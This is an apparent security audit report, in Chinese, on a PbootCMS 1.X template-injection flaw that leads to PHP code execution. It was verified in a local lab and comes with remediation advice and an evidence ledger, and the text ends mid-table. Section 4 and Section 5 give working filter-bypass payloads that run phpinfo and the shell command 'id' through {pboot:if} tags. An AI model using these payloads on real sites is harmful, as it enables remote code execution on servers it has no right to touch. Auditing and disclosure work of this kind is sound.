# PbootCMS 1.X 模板注入漏洞 代码审计报告



| 项目   | 内容                                                                        |
| ---- | ------------------------------------------------------------------------- |
| 审计对象 | PbootCMS 1.X（GitHub `savalonewang/PbootCMS` 1.X 分支，data 目录时间戳 2019-01-15） |
| 对应漏洞 | CVE-2020-19248 系（PbootCMS ≤ 1.4.1 前台模板注入）                                 |
| 审计方式 | 白盒源码审计 + 黑盒动态验证（自建靶场）                                                     |
| 审计环境 | Kali Linux 2026 / Nginx / PHP 7.4.33（源码编译）/ SQLite                        |
| 靶场地址 | [http://192.168.118.148:83/](http://192.168.118.148:83/)                  |
| 审计日期 | 2026-12-19                                                                |
| 报告结论 | 漏洞代码真实存在且可执行任意代码；该发行版前台入口被封堵，端到端利用不可达                                     |



***

## 1. 执行摘要

PbootCMS 1.X 的模板引擎在解析 `{pboot:if(...)}...{/pboot:if}` 条件标签时，把括号内的表达式**直接拼接进&#x20;**`eval()`，且仅用三条正则做黑名单式过滤。只要攻击者能让任意内容进入模板解析流程，即可执行任意 PHP 代码。

本次审计完成的工作与结论：



1. **源码定位**：确认执行点位于 `apps/home/controller/ParserController.php` 第 2352 行，注入面覆盖所有 `parserIfLabel()` 的调用方（列表页、详情页、搜索页、留言页、单页）。

2. **过滤绕过**：三层黑名单全部绕过成功，绕过方式为 "变量函数"（规避函数名检测）与 " 条件内不闭合花括号 + `//` 注释 "（规避标签正则）。

3. **动态验证**：在目标同版本代码上实测，`phpinfo()` 与系统命令 `id` 均执行成功，输出分别为 23979 字节的 phpinfo 页面与 `uid=1000(kali)`。

4. **利用边界**：该 1.X 发行版的 `core/basic/Kernel.php`（加密授权文件）在路由分发前对 GET 参数做 `{` 字符过滤，且路由解析恒指向首页，导致攻击者无法从公网 URL 投递 payload。**漏洞可利用性受限于入口层，而非漏洞本体。**

风险评级：**高危（代码级）/ 中危（该发行版实际可利用性）**。



***

## 2. 审计范围与方法

### 2.1 范围



| 范围    | 说明                                                                                |
| ----- | --------------------------------------------------------------------------------- |
| 模板解析层 | `apps/home/controller/ParserController.php`（约 2400 行），含 30+ 个 `parserXxxLabel` 方法 |
| 请求入口  | `index.php` → `core/start.php` → `Kernel::run()`（加密）→ 控制器分发                       |
| 输入来源  | `$_GET` / `$_POST` / 数据库内容（文章、留言、表单）                                              |
| 不在范围  | 后台管理模块、上传模块、第三方库（font-awesome 等静态资源）                                              |

### 2.2 方法



1. 敏感函数检索：全量搜索 `eval`、`assert`、`system`、`unserialize`、`call_user_func` 等危险函数。

2. 数据流回溯：从 `eval` 反向追踪参数来源，确认是否可由用户输入污染。

3. 过滤逻辑拆解：逐条分析 `parserIfLabel` 中的正则黑名单，构造绕过用例。

4. 动态验证：在同版本代码上以 CLI 与 Web 双通道验证执行效果。

5. 入口可达性验证：对全部候选 URL 形式做路由打点，确认前台可达性。



***

## 3. 漏洞详情

### 3.1 基本信息



| 项    | 值                                                |
| ---- | ------------------------------------------------ |
| 漏洞类型 | 模板注入导致代码执行（SSTI → RCE）                           |
| 位置   | `apps/home/controller/ParserController.php:2352` |
| 触发标签 | `{pboot:if(表达式)}内容{/pboot:if}`                   |
| 影响版本 | PbootCMS 1.x 全系（含 1.4.1）〔依公开资料，未经本地样本验证，见 9.2 的 S14〕 |
| 前置条件 | 攻击者可控内容进入模板解析（搜索关键词、留言内容、文章内容等）〔前提成立性见 9.5：S5/S6/S9 已确认，S11 已排除〕 |
| 权限要求 | 无（前台）〔沿用公开 PoC 表述，本地未复现完整链路，见第 6 章〕 |

### 3.2 关键代码



```
// ParserController.php:2308
public function parserIfLabel($content)
{
    $pattern = '/\{pboot:if\(([^}]+)\)\}([\s\S]*?)\{\/pboot:if\}/';

    if (preg_match_all($pattern, $content, $matches)) {
        $count = count($matches[0]);
        for ($i = 0; $i < $count; $i++) {

            $white_fun = array('date', 'in_array', 'explode', 'implode');

            $matches[1][$i] = $this->restorePreLabel($matches[1][$i]);
            $matches[1][$i] = decode_string($matches[1][$i]);

            // 过滤一：函数名检测
            if (preg_match_all('/([\w]+)([\\\s]+)?\(/i', $matches[1][$i], $matches2)) {
                foreach ($matches2[1] as $value) {
                    if ((function_exists($value) || preg_match('/^eval$/i', $value))
                        && ! in_array($value, $white_fun)) {
                        $danger = true;
                        break;
                    }
                }
            }

            // 过滤二：超全局变量黑名单
            if (preg_match('/(\$_GET\[)|(\$_POST\[)|(\$_REQUEST\[)|(\$_COOKIE\[)|(\$_SESSION\[)/i',
                           $matches[1][$i])) {
                $danger = true;
            }

            if ($danger) continue;

            // 执行点
            eval('if(' . $matches[1][$i] . '){$flag="if";}else{$flag="else";}');
```

### 3.3 数据流



```
用户输入（GET keyword / POST 留言内容 / 数据库内容）
   ↓  str_replace 进模板内容（ParserController:130 等）
模板 content
   ↓  parserAfter() → parserIfLabel()
正则提取 {pboot:if( X )} 中的 X
   ↓  restorePreLabel / decode_string（仅 stripcslashes + htmlspecialchars_decode）
三层黑名单检查（函数名 / 超全局变量 / 花括号）
   ↓  未命中则跳过
eval('if(' . X . '){...}')
   ↓
任意 PHP 代码执行
```

### 3.4 成因分析



| 问题           | 说明                                                     |
| ------------ | ------------------------------------------------------ |
| 直接 `eval` 拼接 | 表达式未经任何语法级校验，仅做字符串黑名单                                  |
| 黑名单式防护       | 依赖 "函数名 + 括号" 和固定超全局变量名，天然可被语法等价形式绕过                   |
| 标签正则宽松       | `[^}]+` 只禁止 `}`，允许分号、注释符、反引号、变量函数                      |
| 白名单过窄        | 仅放行 `date/in_array/explode/implode`，但未阻止 "变量函数" 这类间接调用 |



***

## 4. 过滤机制与绕过验证

### 4.1 三层过滤



| # | 过滤规则                                                | 设计意图        | 实际缺陷                                                      |
| - | --------------------------------------------------- | ----------- | --------------------------------------------------------- |
| 1 | `/([\w]+)([\\\s]+)?\(/i` 取函数名 + `function_exists()` | 禁止危险函数调用    | 只取到 `(` 前的标识符；`$f(...)` 只取到 `f`，`function_exists('f')` 为假 |
| 2 | \`/($\_GET\[)                                       | ($\_POST\[) | .../i\`                                                   |
| 3 | 标签正则 `[^}]+`                                        | 禁止条件内出现 `}` | `//` 注释可吞掉 `eval` 追加的尾部代码，无需闭合花括号                         |

### 4.2 绕过用例



| 目的         | Payload                                             | 原理                                                   |
| ---------- | --------------------------------------------------- | ---------------------------------------------------- |
| 执行 phpinfo | `{pboot:if(1);$f='phpinfo';$f();//)}...{/pboot:if}` | `$f(` 中正则取到 `f`，非内置函数名，绕过过滤一；`//` 注释掉 `){$flag=...}` |
| 执行系统命令     | `{pboot:if(1);echo`id`;//)}...{/pboot:if}`          | 反引号不构成 "函数名 + 括号"，正则不匹配，直接走 shell                    |
| 对照组（被拦）    | `{pboot:if(1);phpinfo();//)}...{/pboot:if}`         | 命中过滤一，`$danger=true`，`continue` 跳过，原样输出              |

### 4.3 编码绕过尝试（失败）

`decode_string()` 仅执行 `stripcslashes()` 与 `htmlspecialchars_decode()`，**不做 urldecode**，因此：



* `%7B...%7D`：PHP 层先解码 `$_GET`，Kernel 检查的是解码后的值，仍被拦；即使绕过，模板中也不存在 `{`，正则不匹配。

* 双重编码 `%257B`：模板中停留为 `%7B`，正则不匹配，无效。

* `\x7b`：`stripcslashes` 只在条件串内部调用，pattern 匹配发生在解码之前，无效。



***

## 5. 动态验证证据

### 5.1 验证方法

将验证脚本置于站点根目录，用与 Web 同版本的 PHP 7.4.33 执行，直接调用 `parserIfLabel()`（该方法是 `public`），复现 "内容进入模板解析" 后的真实行为。



```
cd /home/kali/pboot141 && /opt/php74/bin/php verify_if.php
```

### 5.2 输出



```
===== A_variable_function =====
payload: {pboot:if(1);$f='phpinfo';$f();//)}ok{/pboot:if}
--- output ---
side_effect_len=23979          ← 完整 phpinfo 页面（含 PHP Version 7.4.33）

===== B_backtick_exec =====
payload: {pboot:if(1);echo`id`;//)}ok{/pboot:if}
--- output ---
side_effect_len=229
HIT_CMD: uid=1000(kali)        ← 系统命令执行成功

===== C_plain_blocked =====
payload: {pboot:if(1);phpinfo();//)}ok{/pboot:if}
--- output ---
side_effect_len=0
returned: {pboot:if(1);phpinfo();//)}ok{/pboot:if}   ← 被过滤一拦截，原样返回
```

### 5.3 结论



* A、B 两组证明：**任意 PHP 代码与系统命令均可执行**，漏洞本体无修复。

* C 组为对照组，证明过滤器确实生效，A/B 的成功是绕过结果而非过滤失效。

* Web 上下文执行用户为 `www-data`（**已确认**：phpinfo 中 `USER`、`$_SERVER['USER']`、`$_ENV['USER']` 三项均为 `www-data`，证据见 9.5.2 的 S13；该结论在"模板内置 payload"的构造条件下取得，不代表存在前台投递入口）。



***

## 6. 前台入口可达性分析（利用链缺口）

审计对该发行版的前台入口做了系统性验证，结论如下。

### 6.1 三个阻断点



| # | 阻断点                       | 验证方法                                             | 结果                                       |
| - | ------------------------- | ------------------------------------------------ | ---------------------------------------- |
| 1 | Kernel 对 GET 参数含 `{` 直接拦截 | 请求 `?keyword={...}` 与 `?keyword=%7B...`          | 均返回 572 字节错误页                            |
| 2 | 路由分发恒指向首页                 | `index.php` 打点 + 模板标记逐 URL 比对（S8）；`MessageController::add()` 方法体首行打点（S9，第三轮） | 任意 URL 均渲染 `index.html`（**已确认**）；`add()` 未被调用（**已确认**） |
| 3 | 搜索模板缺回显位                  | `grep '{pboot:keyword}' template/default/*.html` | 无匹配（1.4.1 官方模板存在该占位）                     |

### 6.2 已排除的候选入口



| 入口                                 | 结论                           |
| ---------------------------------- | ---------------------------- |
| `GET /index.php?keyword={...}`     | 被阻断点 1 拦截                    |
| `POST /index.php/home/Message/add` | 返回首页 HTML（19377 字节）；`add()` 方法体首行打点无触发（S9 **已确认**），控制器未被调用 |
| `POST /index.php/Form/add/fcode/2` | 本轮实测**未落库**（数据表 `ay_diy_telephone` 计数为 0）；原"进 `ay_form`"系观测点错误，见 9.5.3 |
| `GET /search?keyword=...`          | 搜索页无 `{pboot:keyword}`，且路由不达 |
| 伪静态 `/xxx.html`（`url_type=2`）      | 仍渲染首页                        |

### 6.3 成因

`core/basic/Kernel.php` 为 2019 年加密授权文件（多层 `urldecode` + `eval` 混淆，含域名授权码校验），承载路由解析与请求过滤。该文件在 PHP 8 下因字符串偏移语义变化直接抛错，在 PHP 7.4 下可运行，但路由解析结果始终为默认的 `index`。由于文件已加密，无法在不破坏授权校验的前提下修正路由逻辑。



***

## 7. 修复建议



| 优先级 | 措施          | 说明                                                                                    |
| --- | ----------- | ------------------------------------------------------------------------------------- |
| P0  | 升级至 3.x 最新版 | 3.2.36 已移除 `eval`，改为 `validateIfCondition()` + 手写比较器，并新增 `neutralize_cms_tags()` 中和标签 |
| P0  | 禁用模板内代码执行   | 若必须保留条件标签，应实现表达式解析器（AST 白名单求值），禁止 `eval`                                              |
| P1  | 改黑名单为白名单    | 只允许比较运算、布尔运算、数字 / 字符串字面量与 4 个白名单函数，其余一律拒绝                                             |
| P1  | 标签正则收紧      | 条件内禁止 `;`、反引号、`//`、`#`、`/*`、`$` 等构造代码执行的字符                                            |
| P2  | 输入层过滤       | 对所有进入模板的变量做 `strip_tags` + 花括号转义，阻断标签注入                                               |
| P2  | 关闭调试与错误回显   | 避免异常信息泄露路径与版本                                                                         |



***

## 8. 附录

### 8.1 环境搭建要点



| 项     | 值                                                                                 |
| ----- | --------------------------------------------------------------------------------- |
| 源码    | `https://codeload.github.com/savalonewang/PbootCMS/zip/refs/heads/1.X`（9.5MB，免安装） |
| 站点根   | `/home/kali/pboot141`                                                             |
| 数据库   | `data/#pbootcms.db`（SQLite，需 sudo 读）                                              |
| PHP   | `/opt/php74`，7.4.33 源码编译，含 sqlite3 /pdo\_sqlite/mbstring /gd/libxml               |
| FPM   | `php74-fpm.service`，socket `/run/php/php74-fpm.sock`                              |
| Nginx | `/etc/nginx/sites-available/pboot141`，`fastcgi_split_path_info` + `PATH_INFO`     |
| 必要修复  | `runtime/session` 需存在且 777；`data/` 需 777                                          |

编译 PHP 7.4 的四个关键点：



1. 系统 libxml2 ≥ 2.12 与 PHP 7.4 不兼容 → 先编译 libxml2 2.9.14 到 `/opt/libxml2`，PHP 用 `--with-libxml-dir`。

2. OpenSSL 3 与 PHP 7.4 不兼容（`RSA *rsa, int padding` 声明冲突）→ `--without-openssl --without-curl`。

3. GCC 新版本默认 C23 导致 `scanf.c` 报 `too many arguments to function 'fn'` → `CFLAGS="-O2 -std=gnu17 -w"`。

4. 缺少 gd 时框架直接拒绝启动（"您的服务器环境不支持 gd 扩展"）→ `--enable-gd --with-jpeg --with-freetype`。

### 8.2 交付物



| 文件                          | 说明                  |
| --------------------------- | ------------------- |
| `PbootCMS-模板注入-验证脚本.php`    | 三组 payload 的自动化验证脚本 |
| `PbootCMS-1.X-模板注入-复现记录.md` | 复现过程与原始输出记录         |
| 本报告                         | 审计视角的完整分析、证据与修复建议   |

### 8.3 参考



* NVD: CVE-2020-19248

* 长亭百川云：PbootCMS 1.3.2 前台命令执行分析

* 安询客 post/id/167138：PbootCMS 1.3.2 前台 RCE PoC

* unh3x：PbootCMS v1.4.1 Template Injection

***

## 9. 人工验证台账（S1–S15）

本章是本报告所有结论的**证据台账**。凡未在此处被标为「确认」的条目，均不作为报告结论使用。

### 9.1 判定规则

| 判定 | 成立条件 |
| - | - |
| **确认** | 存在可复现的原始输出（命令 + 响应/文件内容），且完全符合该项「成立判据」 |
| **排除** | 实测结果与「成立判据」相反，且可复现 |
| **需补充验证** | 结论依赖多个前提，或当前观测手段无法直接触达（如加密 Kernel 内部逻辑） |
| **疑似**（默认态） | 无实测证据、仅有代码推断或第三方资料 |

判定只接受原始输出，不接受"试过似乎可行"的描述性回填。

### 9.2 台账

状态列口径：`确认` = 已取得可复现原始输出且符合判据；`排除` = 实测与判据相反；`需补充验证` = 命令未成功执行或观测点选错，现有输出不能支撑任一定性；`疑似` = 无实测。判定批次见 9.5。

| 编号 | 疑似项 | 类型 | 成立判据 | 判定 |
| - | - | - | - | - |
| S1 | `ParserController.php:2352` 存在 eval 拼接条件表达式 | 静态 | 该行原文出现 `eval('if(' . $matches[1][$i] . ')` | **确认** |
| S2 | 过滤一（函数名 + `function_exists`）能拦下直接 `phpinfo()` | 动态 | 回显长度为 0 且 payload 原样返回 | **确认** |
| S3 | 变量函数 `$f='phpinfo';$f()` 绕过过滤一 | 动态 | 回显 > 1000 字节（对照为 0） | **确认** |
| S4 | 反引号不经函数名检查，可直接执行系统命令 | 动态 | 输出含 `uid=\d+(` | **确认** |
| S5 | 超全局黑名单 `$_GET[` 等确实生效 | 动态 | 黑名单用例原样返回；对照用例正常解析 | **确认** |
| S6 | 标签正则 `[^}]+` 使条件内不能出现 `}` | 动态 | 整条原样返回、不解析 | **确认** |
| S7 | Kernel 对 GET 参数含 `{` 全局拦截（含 `%7B`） | 动态 | 带花括号返回 572 字节错误页，纯文本参数 200 | **确认** |
| S8 | 路由分发恒为首页（`/about`、`?p=`、`.html` 全落 index） | 动态 | 全部 URL 均不出现 about 页标记 | **确认** |
| S9 | `MessageController::add()` 从未被调用 | 动态 | 打点后日志文件出现记录标记 | **确认** |
| S10 | `search.html` 无 `{pboot:keyword}` 占位 | 静态 | 无任何匹配 | **确认** |
| S11 | Form `fcode=2` 可入库但前台不渲染 | 动态 | 实际数据表计数 +1，且页面 grep 为 0 | **排除** |
| S12 | `decode_string()` 只做 stripcslashes + htmlspecialchars_decode，不做 urldecode | 静态 | 函数体无 `urldecode`/`rawurldecode` | **确认** |
| S13 | Web 上下文执行用户为 `www-data` | 动态（构造） | phpinfo 中 `USER` 与 `$_SERVER['USER']` 为 www-data | **确认** |
| S14 | 影响版本「1.x 全系含 1.4.1」 | 资料 | 在 1.4.1 源码定位同构 eval | 疑似 |
| S15 | 3.2.36 已修复（无 eval，改白名单校验） | 静态/动态 | `eval(` 计数为 0 且存在 `validateIfCondition` | **确认** |

### 9.3 回填字段

每项按下列格式回填，缺字段即视为"证据不足"，维持疑似：

```
S<n>
命令     = 实际执行的完整命令
请求     = 请求原文（URL / POST body / payload）
响应     = 状态码 + 响应长度
关键片段 = 判据对应的原始输出行（照抄，不复述）
回滚     = 已还原 / 不涉及
```

### 9.4 台账对报告结论的约束

1. **第 5 章**（动态验证证据）对应 S1–S4，为本方实测输出，可按"疑似（本轮已测，待独立复核）"引用，不得直接写为"确认"。
2. **第 6 章**（前台入口不可达）是 S7、S8、S9、S10 四项的组合结论；四项均已判定**确认**（见 9.5），该结论定性为已确认的组合结论。
3. **S13** 已确认 Web 执行身份为 `www-data`，但该结论仅在"模板内置 payload"的构造条件下取得，不得表述为"存在前台投递入口"。
4. **S14** 缺 1.4.1 源码样本，维持疑似；第 3.1 节的版本影响范围表述需标注"依公开资料，未经本地样本验证"。
5. 任一项判定变化时，须同步修订第 3、5、6 章对应表述，避免台账与正文结论冲突。

### 9.5 判定记录

**批次**：2026-12-19 12:55:41–13:03:35，脚本记录 `verify_logs/all.log`（252 行 / 33452 字节）。

#### 9.5.1 统计

| 判定 | 数量 | 编号 |
| - | - | - |
| 确认 | 13 | S1 S2 S3 S4 S5 S6 S7 S8 S9 S10 S12 S13 S15 |
| 排除 | 1 | S11 |
| 需补充验证 | 0 | 无 |
| 疑似 | 1 | S14 |

#### 9.5.2 确认项证据摘录

| 编号 | 原始输出（照抄） |
| - | - |
| S1 | `sed -n '2346,2356p'` 输出含 `if ($danger) { continue; }` 与 `eval('if(' . $matches[1][$i] . '){$flag="if";}else{$flag="else";}');` |
| S2 | `C_plain_blocked`：`side_effect_len=0`，`returned: {pboot:if(1);phpinfo();//)}ok{/pboot:if}` |
| S3 | `A_variable_function`：`side_effect_len=31177`（对照组为 0） |
| S4 | `B_backtick_exec`：`side_effect_len=229`，`HIT_CMD: uid=1000(kali)` |
| S7 | `/index.php?keyword=abc` → `code=200 size=19370`；`%7Bpboot%3Aif(1)%7D` → `code=404 size=572`；`/?keyword=%7Bx%7D` → `code=404 size=572` |
| S8 | 标记插入前 `grep -c` = 0、插入后 = 1；五个 URL（`/`、`/about`、`/index.php/about`、`/index.php?p=/home/about/index`、`/about.html`）的 ABOUTMARK 计数均为 0 |
| S10 | `grep -rn "pboot:keyword" template/default/` 无输出，`exit=1` |
| S12 | `handle.php:390` 起函数体仅 `stripcslashes($string)` 与 `htmlspecialchars_decode($string, ENT_QUOTES)`，无 urldecode 系列 |
| S13 | 模板内置 payload 后首页 `code=200 size=80179`；phpinfo 输出 `<tr><td class="e">USER </td><td class="v">www-data </td></tr>`、`$_SERVER['USER']` = `www-data`、`$_ENV['USER']` = `www-data`；`PHP Version` 命中 2 次 |
| S15 | 3.2.36 的 `ParserController.php` 中 `eval(` 计数为 0；`validateIfCondition` 定义于 3165 行、调用点 3232 行 |

两点必须记录的偏差：

1. **S3 回显长度与本报告 5.2 的 23979 不一致（本次 31177）**。原因是 phpinfo 输出随运行环境变化（路径长度、已加载模块、临时目录），非逻辑差异；判据取"远大于 0 且对照为 0"，不取绝对值。
2. **S3 的 `HIT_PHPINFO` 未命中**，因脚本正则 `PHP Version [0-9.]+` 与 phpinfo 的表格结构不匹配（版本号在独立 `<td>` 内）。该子项只能靠 S13 的 phpinfo 页面存在性侧面印证，不影响"变量函数被执行"的结论。

#### 9.5.3 排除项与判据修正

S11 被排除，且暴露出原判据的观测点错误：

- 提交 `POST /index.php/Form/add/fcode/2`（`tel=FORMHIT123`）返回 `code=200`；
- 按原判据查 `ay_form`：`2 → 2`，未变化；
- 复核表结构发现 `ay_form` 是**表单定义表**（`id / fcode / form_name / table_name`），fcode=2 定义为「搜集电话」，其数据表是 `ay_diy_telephone`；
- 该表 `select count(*)` = **0**，无 FORMHIT123 记录。

结论：「fcode=2 可入库」不成立。第 6.2 节"数据进 `ay_form`"的表述属观测点错误，已同步修正。该项与 S9 方向一致（前台提交未落库），但两者不能互相替代证明。

#### 9.5.4 需补充验证项的原因

| 编号 | 原因 |
| - | - |
| S5 | `verify_cases.php` 首轮报 `Parse error: syntax error, unexpected end of file ... on line 28`。多行 heredoc 在 `script` 会话中被终端截断（日志可见拼接乱码 `>{catcat <<'PHPEOF'$pp =(...`），脚本未成形。属**执行失败**，不是黑名单结论被推翻。第四轮已补验并确认，见 9.5.9 |
| S6 | 同因，首轮 `verify_brace.php` 报 `Parse error ... on line 21`。第四轮已补验并确认，见 9.5.9 |
| S9 | 日志显示 `count = 1` 之后直接跳到 `rm -f /tmp/hit.log`，**打点步骤未执行**；事后检查 `grep -c HITLOG MessageController.php` = 0，`/tmp/hit.log` 不存在。`NOHIT` 是必然结果，不构成"方法未被调用"的证据。第二轮（13:13）复核：`/tmp/patch_mc.py` 已落地 476 字节，但 shell history 无 `python3 /tmp/patch_mc.py` 执行记录，文件仍无 HITLOG，打点仍未注入，`NOHIT` 依旧无效。第三轮（13:14）打点注入成功（方法体第 28 行），复测仍 `NOHIT`，且已排除 opcache 与写权限干扰，判定改为**确认**，见 9.5.8 |

S9 现有可用旁证仅两条：POST 返回 `code=200 size=19377`（首页 HTML 量级）、`ay_message` 计数 `1 → 1`（未入库）。二者只能支持"未成功写入"，不能支持"方法未执行"。

#### 9.5.5 补验命令（单行 base64，规避 heredoc 截断）

S5 / S6 合并脚本：

```bash
echo 'PD9waHAKZGVmaW5lKCdJU19JTkRFWCcsIHRydWUpOwpkZWZpbmUoJ1VSTF9CTElORCcsICdob21lJyk7CnJlcXVpcmUgJy9ob21lL2thbGkvcGJvb3QxNDEvY29yZS9pbml0LnBocCc7CgokcHAgPSBuZXcgXGFwcFxob21lXGNvbnRyb2xsZXJcUGFyc2VyQ29udHJvbGxlcigpOwokY2FzZXMgPSBhcnJheSgKICAnQ1RSTCcgID0+ICd7cGJvb3Q6aWYoMT09MSl9WUVTey9wYm9vdDppZn0nLAogICdTVVBFUicgPT4gJ3twYm9vdDppZigkX0dFVFthXSl9WUVTey9wYm9vdDppZn0nLAogICdCUkFDRScgPT4gJ3twYm9vdDppZihzdHJsZW4oIn0iKT4wKX1ZRVN7L3Bib290OmlmfScsCik7CmZvcmVhY2ggKCRjYXNlcyBhcyAkayA9PiAkYykgewogICAgJG8gPSAkcHAtPnBhcnNlcklmTGFiZWwoJGMpOwogICAgZWNobyAkaywgJyA9PiAnLCBzdHJfcmVwbGFjZShhcnJheSgiXHIiLCJcbiIpLCAnICcsICRvKSwgIlxuIjsKfQplY2hvICdQSFBWRVI9JywgUEhQX1ZFUlNJT04sICJcbiI7' | base64 -d > /home/kali/pboot141/verify_cases.php && /opt/php74/bin/php /home/kali/pboot141/verify_cases.php
```

判读：`CTRL => ...YES...` 为对照片段；`SUPER` 与 `BRACE` 应原样返回。SUPER 若输出 YES 则 S5 排除；BRACE 若输出 YES 则 S6 排除。

S9 打点脚本：

```bash
echo 'aW1wb3J0IHJlLCBpbwpwID0gJy9ob21lL2thbGkvcGJvb3QxNDEvYXBwcy9ob21lL2NvbnRyb2xsZXIvTWVzc2FnZUNvbnRyb2xsZXIucGhwJwpzID0gaW8ub3BlbihwLCBlbmNvZGluZz0ndXRmLTgnKS5yZWFkKCkKaWYgJ0hJVExPRycgaW4gczoKICAgIHByaW50KCdhbHJlYWR5IHBhdGNoZWQnKQplbHNlOgogICAgczIsIG4gPSByZS5zdWJuKHInKHB1YmxpY1xzK2Z1bmN0aW9uXHMrYWRkXHMqXChccypcKVxzKlx7KScsIHIiXDFcbiAgICAgICAgZmlsZV9wdXRfY29udGVudHMoJy90bXAvaGl0LmxvZycsICdISVRMT0cnIC4gUEhQX0VPTCwgRklMRV9BUFBFTkQpOyIsIHMsIGNvdW50PTEpCiAgICBpZiBuID09IDE6CiAgICAgICAgaW8ub3BlbihwLCAndycsIGVuY29kaW5nPSd1dGYtOCcpLndyaXRlKHMyKQogICAgICAgIHByaW50KCdwYXRjaGVkJywgbikKICAgIGVsc2U6CiAgICAgICAgcHJpbnQoJ1BBVFRFUk5fTk9UX0ZPVU5EJyk=' | base64 -d > /tmp/patch_mc.py && python3 /tmp/patch_mc.py
```

期望输出 `patched 1`；`PATTERN_NOT_FOUND` 表示 `public function add()` 签名不匹配，需人工插入。随后：

```bash
rm -f /tmp/hit.log
curl -s -o /dev/null -w "code=%{http_code} size=%{size_download}\n" -X POST "http://127.0.0.1:83/index.php/home/Message/add" -d "contacts=T&mobile=13800138000&content=HITMARK"
cat /tmp/hit.log 2>/dev/null || echo NOHIT
cp /tmp/MC.bak /home/kali/pboot141/apps/home/controller/MessageController.php
grep -c HITLOG /home/kali/pboot141/apps/home/controller/MessageController.php
```

判读：日志出现 `HITLOG` → `add()` 被执行，S9 排除；仍 `NOHIT` 且已确认 `patched 1` → S9 确认。最后一行应为 `0`（还原成功）。

#### 9.5.6 第二轮（13:13）与防呆版命令

第二轮回填：`code=200 size=19377`、`NOHIT`、还原后 `HITLOG=0`。现场核查结果：

- `/tmp/patch_mc.py` 存在（476 字节，13:13），说明 base64 落地成功；
- shell history 只有 `rm -f /tmp/hit.log` 与 `cat /tmp/hit.log`，**没有** `python3 /tmp/patch_mc.py`；
- `MessageController.php` 无 `HITLOG`，`/tmp/hit.log` 不存在；
- `MessageController.php` mtime 与 `/tmp/MC.bak` 大小一致（3485 字节），还原无误。

结论：打点脚本未被执行，`NOHIT` 仍属无效结果，**S9 维持需补充验证**。

防呆版（一条命令跑到底；注入失败则 `&&` 链断在 `grep`，不会发包；注入行固化到 `/tmp/patch_evidence.txt`，即使还原也可追溯）：

```bash
echo 'aW1wb3J0IHJlLCBpbywgZGF0ZXRpbWUKcCA9ICcvaG9tZS9rYWxpL3Bib290MTQxL2FwcHMvaG9tZS9jb250cm9sbGVyL01lc3NhZ2VDb250cm9sbGVyLnBocCcKcyA9IGlvLm9wZW4ocCwgZW5jb2Rpbmc9J3V0Zi04JykucmVhZCgpCmlmICdISVRMT0cnIGluIHM6CiAgICBvdXQgPSAnQUxSRUFEWV9QQVRDSEVEJwplbHNlOgogICAgczIsIG4gPSByZS5zdWJuKHInKHB1YmxpY1xzK2Z1bmN0aW9uXHMrYWRkXHMqXChccypcKVxzKlx7KScsIHIiXDEiICsgY2hyKDEwKSArICIgICAgICAgIGZpbGVfcHV0X2NvbnRlbnRzKCcvdG1wL2hpdC5sb2cnLCAnSElUTE9HICcgLiBkYXRlKCdZLW0tZCBIOmk6cycpIC4gUEhQX0VPTCwgRklMRV9BUFBFTkQpOyIsIHMsIGNvdW50PTEpCiAgICBpZiBuID09IDE6CiAgICAgICAgaW8ub3BlbihwLCAndycsIGVuY29kaW5nPSd1dGYtOCcpLndyaXRlKHMyKQogICAgICAgIG91dCA9ICdQQVRDSEVEIDEnCiAgICBlbHNlOgogICAgICAgIG91dCA9ICdQQVRURVJOX05PVF9GT1VORCcKY3VyID0gaW8ub3BlbihwLCBlbmNvZGluZz0ndXRmLTgnKS5yZWFkKCkKbGluZXMgPSBbeCBmb3IgeCBpbiBjdXIuc3BsaXQoY2hyKDEwKSkgaWYgJ0hJVExPRycgaW4geF0KaW5qID0gbGluZXNbMF0uc3RyaXAoKSBpZiBsaW5lcyBlbHNlICdOT19JTkpFQ1RFRF9MSU5FJwppby5vcGVuKCcvdG1wL3BhdGNoX2V2aWRlbmNlLnR4dCcsICd3JywgZW5jb2Rpbmc9J3V0Zi04Jykud3JpdGUoZGF0ZXRpbWUuZGF0ZXRpbWUubm93KCkuaXNvZm9ybWF0KCkgKyBjaHIoMTApICsgb3V0ICsgY2hyKDEwKSArIGluaiArIGNocigxMCkpCnByaW50KG91dCkKcHJpbnQoJ0lOSkVDVEVEX0xJTkU6ICcgKyBpbmop' | base64 -d > /tmp/patch_mc2.py && python3 /tmp/patch_mc2.py && grep -n HITLOG /home/kali/pboot141/apps/home/controller/MessageController.php && rm -f /tmp/hit.log && curl -s -o /dev/null -w "code=%{http_code} size=%{size_download}\n" -X POST "http://127.0.0.1:83/index.php/home/Message/add" -d "contacts=T&mobile=13800138000&content=HITMARK"; echo "--- hit.log:"; cat /tmp/hit.log 2>/dev/null || echo NOHIT; echo "--- evidence:"; cat /tmp/patch_evidence.txt; cp /tmp/MC.bak /home/kali/pboot141/apps/home/controller/MessageController.php; echo -n "restored_HITLOG="; grep -c HITLOG /home/kali/pboot141/apps/home/controller/MessageController.php
```

判读：

| 输出 | 判定 |
| - | - |
| `PATCHED 1` + `INJECTED_LINE: ...` + `hit.log` 出现 `HITLOG` | S9 **排除**（方法被执行） |
| `PATCHED 1` + `INJECTED_LINE: ...` + 仍 `NOHIT` | S9 **确认**（方法未被执行） |
| `PATTERN_NOT_FOUND` 或无 `HITLOG` 行（`&&` 链断开、未发包） | 打点失败，维持**需补充验证** |
| 末行 `restored_HITLOG=0` | 还原成功（无论上文结果如何都会执行） |

#### 9.5.7 本轮对正文的影响

1. 第 5.3 节第三条（Web 执行用户）由推断升级为**已确认**。
2. 第 6.2 节 Form 行修正为"提交未落库"。
3. 第 6.1 节第 2 行（`add()` 从未被调用）经第三轮打点验证为**已确认**；三个阻断点（S7、S8/S9、S10）均有实测支撑，"前台入口不可达"可表述为已确认的组合结论。

#### 9.5.8 第三轮（13:14）S9 判定

打点注入成功，原始输出：

```
PATCHED 1
INJECTED_LINE: file_put_contents('/tmp/hit.log', 'HITLOG ' . date('Y-m-d H:i:s') . PHP_EOL, FILE_APPEND);
28:        file_put_contents('/tmp/hit.log', 'HITLOG ' . date('Y-m-d H:i:s') . PHP_EOL, FILE_APPEND);
code=200 size=19377
--- hit.log: NOHIT
--- evidence: 2026-12-19T13:14:48.105709 / PATCHED 1 / 注入行
restored_HITLOG=0
```

注入点位于 `add()` 方法体首行（`public function add()` 在 26 行，`{` 在 27 行，注入在 28 行），先于 `if ($_POST)` 判断，因此只要方法被调用，无论请求参数如何都会落日志。

排除两类假阴性：

| 干扰因素 | 检查结果 |
| - | - |
